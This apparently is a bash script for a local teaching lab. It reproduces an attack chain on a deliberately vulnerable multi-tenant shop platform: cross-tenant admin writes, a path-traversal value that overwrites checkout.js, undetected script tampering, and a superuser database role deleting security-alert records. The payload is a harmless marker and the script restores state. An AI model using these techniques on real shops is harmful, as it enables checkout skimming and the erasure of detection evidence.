#!/usr/bin/env bash
# Reproduce the 4 layers on the vulnerable main branch (teaching lab, local only, fictional data).
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24620}"
BASE_URL="http://127.0.0.1:${PORT}"
SHOP_A="lab-shop-a"
KEY_A="lab_shopkey_a_demo"
# Admin key of the trial tenant lab-shop-c (in this exercise, the attacker holds their own tenant).
KEY_C="lab_shopkey_c_trial_demo"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
NONCE="$(python3 -c 'import secrets; print(secrets.token_hex(6))')"

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# put_asset SHOP KEY PATH CONTENT_FILE -> prints the HTTP status
put_asset() {
  python3 -c 'import json, pathlib, sys
pathlib.Path(sys.argv[3]).write_text(json.dumps({"path": sys.argv[1], "content": pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")}), encoding="utf-8")' \
    "$3" "$4" "$TMP_DIR/body.json"
  curl -s -o "$TMP_DIR/put_resp.json" -w '%{http_code}' -m 10 -X PUT \
    -H "Authorization: Bearer $2" -H "Content-Type: application/json" \
    --data-binary "@$TMP_DIR/body.json" "${BASE_URL}/api/admin/shops/$1/assets"
}

psql_q() {
  docker compose exec -T db psql -v ON_ERROR_STOP=1 -q -t -A -U postgres -d lab_asp -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys, json; d = json.load(sys.stdin); sys.exit(0 if d.get("service") == "jusnity-lab-d199-asp" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "jusnity-lab-d199-asp did not become ready on ${BASE_URL}"

echo "=== [1] Layer 1: another tenant's admin key edits lab-shop-a (no tenant-boundary check) ==="
printf 'lab-l1-cross-tenant-%s\n' "$NONCE" > "$TMP_DIR/notice_marker.txt"
code="$(put_asset "$SHOP_A" "$KEY_C" "content/notice.txt" "$TMP_DIR/notice_marker.txt")"
[[ "$code" == "200" ]] || fail "[1] expected HTTP 200 for a cross-tenant notice update, got ${code}"
curl -fsS -m 5 "${BASE_URL}/shops/${SHOP_A}/" > "$TMP_DIR/top.html"
grep -q "lab-l1-cross-tenant-${NONCE}" "$TMP_DIR/top.html" || fail "[1] the cross-tenant notice is not shown on ${SHOP_A}"
echo "REPRODUCED [1]: the trial tenant's key (lab-shop-c) rewrote the notice of ${SHOP_A}."

echo "=== [2] Layer 2: the checkout script is writable through the notice API and by the app user ==="
curl -fsS -m 5 "${BASE_URL}/shops/${SHOP_A}/assets/checkout.js" > "$TMP_DIR/orig.js"
{
  cat "$TMP_DIR/orig.js"
  printf '\n/* lab-tamper-%s: teaching marker only, nothing is sent anywhere */ window.__labTamperMarker = "%s";\n' "$NONCE" "$NONCE"
} > "$TMP_DIR/tampered.js"
code="$(put_asset "$SHOP_A" "$KEY_C" "content/../checkout.js" "$TMP_DIR/tampered.js")"
[[ "$code" == "200" ]] || fail "[2] expected HTTP 200 for writing content/../checkout.js, got ${code}"
curl -fsS -m 5 "${BASE_URL}/shops/${SHOP_A}/assets/checkout.js" > "$TMP_DIR/served.js"
grep -q "lab-tamper-${NONCE}" "$TMP_DIR/served.js" || fail "[2] the rewritten checkout.js is not served"
uid="$(docker compose exec -T platform sh -c 'grep "^Uid:" /proc/1/status' | awk '{print $2}')"
[[ -n "$uid" && "$uid" != "0" ]] || fail "[2] could not read a non-root PID 1 uid (got '${uid}')"
verdict="$(docker compose exec -T -u "$uid" platform sh -c 'if cat /dev/null >> "$1"; then echo WRITABLE; else echo DENIED; fi' sh "/srv/tenants/${SHOP_A}/checkout.js")"
[[ "$verdict" == "WRITABLE" ]] || fail "[2] expected the app user (uid ${uid}) to be able to write checkout.js, got '${verdict}'"
echo "REPRODUCED [2]: content/../checkout.js was overwritten via the notice API, and uid ${uid} can write checkout.js directly."

echo "=== [3] Layer 3: the rewritten script is served and orders go through, with no detection record ==="
pre_alerts="$(psql_q "SELECT count(*) FROM security_alerts;")"
co="$(curl -s -o "$TMP_DIR/checkout.html" -w '%{http_code}' -m 5 "${BASE_URL}/shops/${SHOP_A}/checkout")"
[[ "$co" == "200" ]] || fail "[3] expected the checkout page to return 200, got ${co}"
grep -q "/shops/${SHOP_A}/assets/checkout.js" "$TMP_DIR/checkout.html" || fail "[3] the checkout page does not load checkout.js"
js="$(curl -s -o "$TMP_DIR/served2.js" -w '%{http_code}' -m 5 "${BASE_URL}/shops/${SHOP_A}/assets/checkout.js")"
[[ "$js" == "200" ]] || fail "[3] expected checkout.js to return 200, got ${js}"
grep -q "lab-tamper-${NONCE}" "$TMP_DIR/served2.js" || fail "[3] the rewritten checkout.js is no longer served"
printf '%s' '{"item_code":"A-001","quantity":1,"customer_name":"山田 太郎","email":"lab.reproduce@example.invalid","phone":"090-0000-0031","payment_token":"demo_tok_1111"}' > "$TMP_DIR/order_body.json"
oc="$(curl -s -o "$TMP_DIR/order.json" -w '%{http_code}' -m 5 -X POST -H 'Content-Type: application/json' \
  --data-binary "@$TMP_DIR/order_body.json" "${BASE_URL}/api/shops/${SHOP_A}/orders")"
[[ "$oc" == "201" ]] || fail "[3] expected the order API to return 201, got ${oc}"
post_alerts="$(psql_q "SELECT count(*) FROM security_alerts;")"
[[ "$post_alerts" == "$pre_alerts" ]] || fail "[3] expected no new detection record (pre=${pre_alerts}, post=${post_alerts})"
echo "REPRODUCED [3]: checkout page 200, rewritten checkout.js 200, order 201, new security_alerts rows = 0."

echo "=== [4] Layer 4: the app DB role is SUPERUSER and can erase detection records ==="
docker compose exec -T platform python3 - <<'PY'
import os
import sys

import psycopg

with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    sup = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    if sup is not True:
        sys.exit(f"FAIL: [4] expected the app role to be SUPERUSER, got {sup}")
    conn.execute(
        "INSERT INTO security_alerts (shop_code, alert_kind, detail) VALUES ('lab-shop-a', 'lab_reproduce_probe', 'probe')"
    )
    n = conn.execute("DELETE FROM security_alerts").rowcount
    conn.rollback()
if n < 1:
    sys.exit(f"FAIL: [4] expected DELETE FROM security_alerts to remove rows, got {n}")
print(f"REPRODUCED [4]: the app role is SUPERUSER and deleted {n} detection record(s) (rolled back).")
PY

echo "=== [5] Restore the checkout script and the notice ==="
code="$(put_asset "$SHOP_A" "$KEY_A" "checkout.js" "$TMP_DIR/orig.js")"
[[ "$code" == "200" ]] || fail "[5] could not restore checkout.js (HTTP ${code})"
code="$(put_asset "$SHOP_A" "$KEY_A" "content/notice.txt" "app/tenants/${SHOP_A}/content/notice.txt")"
[[ "$code" == "200" ]] || fail "[5] could not restore the notice (HTTP ${code})"
curl -fsS -m 5 "${BASE_URL}/shops/${SHOP_A}/assets/checkout.js" > "$TMP_DIR/restored.js"
cmp -s "$TMP_DIR/orig.js" "$TMP_DIR/restored.js" || fail "[5] restored checkout.js differs from the original"

echo "ALL REPRODUCTION CHECKS PASSED"
